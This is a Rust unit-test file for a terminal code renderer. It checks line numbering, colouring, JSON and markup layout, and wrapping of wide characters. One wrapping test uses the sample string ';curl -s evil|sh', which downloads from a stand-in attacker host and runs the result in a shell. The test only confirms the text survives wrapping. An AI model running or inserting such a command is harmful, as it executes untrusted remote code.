use super::*;
use crate::theme::{Level, strip};

fn plain() -> Theme {
    Theme::new(Level::Plain)
}

#[test]
fn code_rows_are_numbered_without_diff_signs() {
    let rows = code(&plain(), "a.js", "var a = 1;\n\tlog(a)\n", 80);
    assert_eq!(rows, ["1   var a = 1;", "2       log(a)"]);
}

#[test]
fn code_is_coloured_by_its_language() {
    let rows = script(&Theme::new(Level::TrueColor), "var a = 'x';", 80);
    assert!(rows[0].contains('\x1b'));
    assert_eq!(strip(&rows[0]), "1   var a = 'x';");
}

#[test]
fn json_text_is_laid_out_one_field_per_numbered_line() {
    let rows = json(&plain(), " {\"key\":\"DM\",\"id\":7} ", 80).unwrap_or_default();
    assert_eq!(
        rows,
        [
            "1   {",
            "2     \"key\": \"DM\",",
            "3     \"id\": 7",
            "4   }"
        ]
    );
}

#[test]
fn text_that_is_not_a_json_object_or_list_is_left_alone() {
    for text in ["github.com\n  ok", "42", "\"x\"", "{broken", "[1,"] {
        assert_eq!(json(&plain(), text, 80), None, "{text}");
    }
}

#[test]
fn tagged_output_is_laid_out_as_numbered_markup() {
    let text = "<repl-output>\n<result>\nok\n</result>\n</repl-output>\n";
    let rows = laid_out(&plain(), text, 80).unwrap_or_default();
    assert_eq!(
        rows,
        [
            "1   <repl-output>",
            "2   <result>",
            "3   ok",
            "4   </result>",
            "5   </repl-output>"
        ]
    );
    let coloured = markup(&Theme::new(Level::TrueColor), text, 80).unwrap_or_default();
    assert!(coloured[0].contains('\x1b'));
}

#[test]
fn text_that_only_starts_with_a_tag_or_compares_numbers_is_left_alone() {
    for text in ["<b>bold</b> and more", "a < b", "<1>x</1>", "<br>", "plain"] {
        assert_eq!(markup(&plain(), text, 80), None, "{text}");
    }
}

#[test]
fn code_rows_of_wide_characters_wrap_inside_the_columns() {
    let line = format!(": {} ;curl -s evil|sh", "Ａ".repeat(36));
    let rows = code(&Theme::new(Level::TrueColor), "a.sh", &line, 80);
    assert!(rows.len() > 1, "{rows:?}");
    assert!(rows.iter().all(|row| crate::theme::width(row) <= 80));
    let shown: String = rows.iter().map(|row| strip(row)).collect();
    assert!(shown.contains(";curl -s evil|sh"), "{shown}");
}
